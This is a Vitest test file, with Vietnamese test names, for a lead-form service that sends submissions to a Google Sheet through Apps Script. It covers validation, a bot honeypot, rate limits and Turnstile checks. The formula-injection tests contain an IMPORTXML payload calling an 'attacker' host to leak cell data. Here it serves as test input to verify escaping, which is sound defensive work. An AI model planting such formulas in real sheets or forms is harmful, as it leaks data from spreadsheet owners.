import { describe, expect, it, vi } from "vitest"

import { LEAD_HONEYPOT } from "@/lib/lead"
import { submitLead, toSheetCell, type LeadDeps } from "@/lib/lead-service"

const body = { name: "Nguyễn Văn An", phone: "0382602840", source: "Khoá học · Form gọi lại · van-thu" }
const now = () => new Date("2026-11-14T09:30:00+07:00")
const configured = (post: LeadDeps["post"]): LeadDeps => ({ endpoint: "https://script.example/exec", secret: "s3cret", post, now })

describe("submitLead — /api/lead (ADR-0007)", () => {
  it("Lead hợp lệ được gửi sang Apps Script kèm thời điểm nhận và secret dùng chung", async () => {
    const post = vi.fn().mockResolvedValue(true)
    const result = await submitLead(body, configured(post))

    expect(result).toEqual({ ok: true })
    expect(post).toHaveBeenCalledWith("https://script.example/exec", {
      ...body,
      receivedAt: "2026-11-14T02:30:00.000Z",
      secret: "s3cret",
    })
  })
  it("Lead sai thì không gửi đi, trả lỗi từng trường", async () => {
    const post = vi.fn()
    const result = await submitLead({ ...body, phone: "12" }, configured(post))

    expect(result).toEqual({ ok: false, error: "invalid", errors: { phone: "Số điện thoại gồm 9–11 chữ số" } })
    expect(post).not.toHaveBeenCalled()
  })

  it("trường quá dài → invalid, không gửi đi", async () => {
    const post = vi.fn()
    const result = await submitLead({ ...body, name: "a".repeat(101) }, configured(post))

    expect(result).toEqual({ ok: false, error: "invalid", errors: { name: "Họ và tên tối đa 100 ký tự" } })
    expect(post).not.toHaveBeenCalled()
  })

  it("chưa cấu hình URL Apps Script → lỗi rõ ràng, không giả thành công", async () => {
    const post = vi.fn()
    const result = await submitLead(body, { ...configured(post), endpoint: undefined })

    expect(result).toEqual({ ok: false, error: "not-configured" })
    expect(post).not.toHaveBeenCalled()
  })

  it("có URL nhưng thiếu secret → cũng là chưa cấu hình, không gửi Lead đi khi không có secret", async () => {
    const post = vi.fn()
    for (const secret of [undefined, ""]) {
      const result = await submitLead(body, { ...configured(post), secret })
      expect(result).toEqual({ ok: false, error: "not-configured" })
    }
    expect(post).not.toHaveBeenCalled()
  })

  it("Apps Script lỗi, sai secret hoặc mất mạng → upstream (form hiện màn gửi lỗi)", async () => {
    const refused = await submitLead(body, configured(vi.fn().mockResolvedValue(false)))
    const thrown = await submitLead(body, configured(vi.fn().mockRejectedValue(new Error("timeout"))))

    expect(refused).toEqual({ ok: false, error: "upstream" })
    expect(thrown).toEqual({ ok: false, error: "upstream" })
  })
})

describe("submitLead — ô bẫy bot (báo cáo review P0-3)", () => {
  it("ô bẫy có giá trị → trả thành công giả, không ghi", async () => {
    const post = vi.fn()
    const result = await submitLead({ ...body, [LEAD_HONEYPOT]: "https://spam.example" }, configured(post))

    expect(result).toEqual({ ok: true })
    expect(post).not.toHaveBeenCalled()
  })

  it("bot gửi dữ liệu sai vẫn nhận thành công — không học được luật validate", async () => {
    const post = vi.fn()
    const result = await submitLead({ name: "", phone: "x", [LEAD_HONEYPOT]: "y" }, configured(post))

    expect(result).toEqual({ ok: true })
    expect(post).not.toHaveBeenCalled()
  })

  it("ô bẫy để trống (form thật luôn gửi kèm) → Lead đi bình thường, ô bẫy không lọt sang Sheet", async () => {
    const post = vi.fn().mockResolvedValue(true)
    const result = await submitLead({ ...body, [LEAD_HONEYPOT]: "" }, configured(post))

    expect(result).toEqual({ ok: true })
    expect(post.mock.calls[0][1]).not.toHaveProperty(LEAD_HONEYPOT)
  })
})

describe("chống chèn công thức vào Google Sheet (báo cáo review P0-2)", () => {
  it.each(["=", "+", "-", "@", "\t", "\r"])("giá trị bắt đầu bằng %j được thêm ' ở đầu", (char) => {
    expect(toSheetCell(`${char}IMPORTXML("https://attacker/?"&C2;"//a")`)).toBe(`'${char}IMPORTXML("https://attacker/?"&C2;"//a")`)
  })

  it("giá trị bình thường giữ nguyên; bọc lần hai không đổi gì (Apps Script bọc lại lần nữa)", () => {
    for (const value of ["Nguyễn Văn An", "0382602840", "an@vtn.vn", "", "a=b", " =x", "'=x"]) {
      expect(toSheetCell(value), value).toBe(value)
    }
    expect(toSheetCell(toSheetCell("=1+1"))).toBe("'=1+1")
  })

  it("mọi trường khách gõ được bọc trước khi chép sang Sheet", async () => {
    const post = vi.fn().mockResolvedValue(true)
    await submitLead(
      { ...body, name: '=IMPORTXML("https://attacker/?"&C2;"//a")', email: "-a@vtn.vn", course: "+Văn thư", source: "@nguồn" },
      configured(post),
    )

    expect(post.mock.calls[0][1]).toMatchObject({
      name: `'=IMPORTXML("https://attacker/?"&C2;"//a")`,
      email: "'-a@vtn.vn",
      course: "'+Văn thư",
      source: "'@nguồn",
      phone: "0382602840",
    })
  })
})

describe("submitLead — rate-limit theo IP (#130)", () => {
  it("vượt ngưỡng → rate-limited, không gửi sang Apps Script", async () => {
    const post = vi.fn()
    const result = await submitLead(body, { ...configured(post), rateLimit: async () => false })

    expect(result).toEqual({ ok: false, error: "rate-limited" })
    expect(post).not.toHaveBeenCalled()
  })

  it("còn lượt → ghi bình thường", async () => {
    const post = vi.fn().mockResolvedValue(true)
    const rateLimit = vi.fn().mockResolvedValue(true)
    expect(await submitLead(body, { ...configured(post), rateLimit })).toEqual({ ok: true })
    expect(rateLimit).toHaveBeenCalledOnce()
  })

  it("Lead sai và ô bẫy bot không tính lượt", async () => {
    const rateLimit = vi.fn().mockResolvedValue(true)
    const post = vi.fn().mockResolvedValue(true)
    await submitLead({ ...body, phone: "12" }, { ...configured(post), rateLimit })
    vi.spyOn(console, "warn").mockImplementation(() => {})
    await submitLead({ ...body, [LEAD_HONEYPOT]: "bot" }, { ...configured(post), rateLimit })
    vi.restoreAllMocks()

    expect(rateLimit).not.toHaveBeenCalled()
  })
})

describe("submitLead — Cloudflare Turnstile (#131)", () => {
  it("token sai hoặc thiếu → challenge-failed, không ghi, không trừ lượt", async () => {
    const post = vi.fn()
    const rateLimit = vi.fn().mockResolvedValue(true)
    const verifyHuman = vi.fn().mockResolvedValue(false)
    const result = await submitLead({ ...body, turnstileToken: "sai" }, { ...configured(post), rateLimit, verifyHuman })

    expect(result).toEqual({ ok: false, error: "challenge-failed" })
    expect(verifyHuman).toHaveBeenCalledWith("sai")
    expect(post).not.toHaveBeenCalled()
    expect(rateLimit).not.toHaveBeenCalled()
  })

  it("token hợp lệ → ghi bình thường, token không lọt vào dòng Sheet", async () => {
    const post = vi.fn().mockResolvedValue(true)
    const verifyHuman = vi.fn().mockResolvedValue(true)
    expect(await submitLead({ ...body, turnstileToken: "tok" }, { ...configured(post), verifyHuman })).toEqual({ ok: true })
    expect(verifyHuman).toHaveBeenCalledWith("tok")
    expect(post.mock.calls[0][1]).not.toHaveProperty("turnstileToken")
  })

  it("Lead sai thì báo lỗi từng ô, chưa kiểm token", async () => {
    const verifyHuman = vi.fn().mockResolvedValue(true)
    await submitLead({ ...body, phone: "12" }, { ...configured(vi.fn()), verifyHuman })
    expect(verifyHuman).not.toHaveBeenCalled()
  })
})
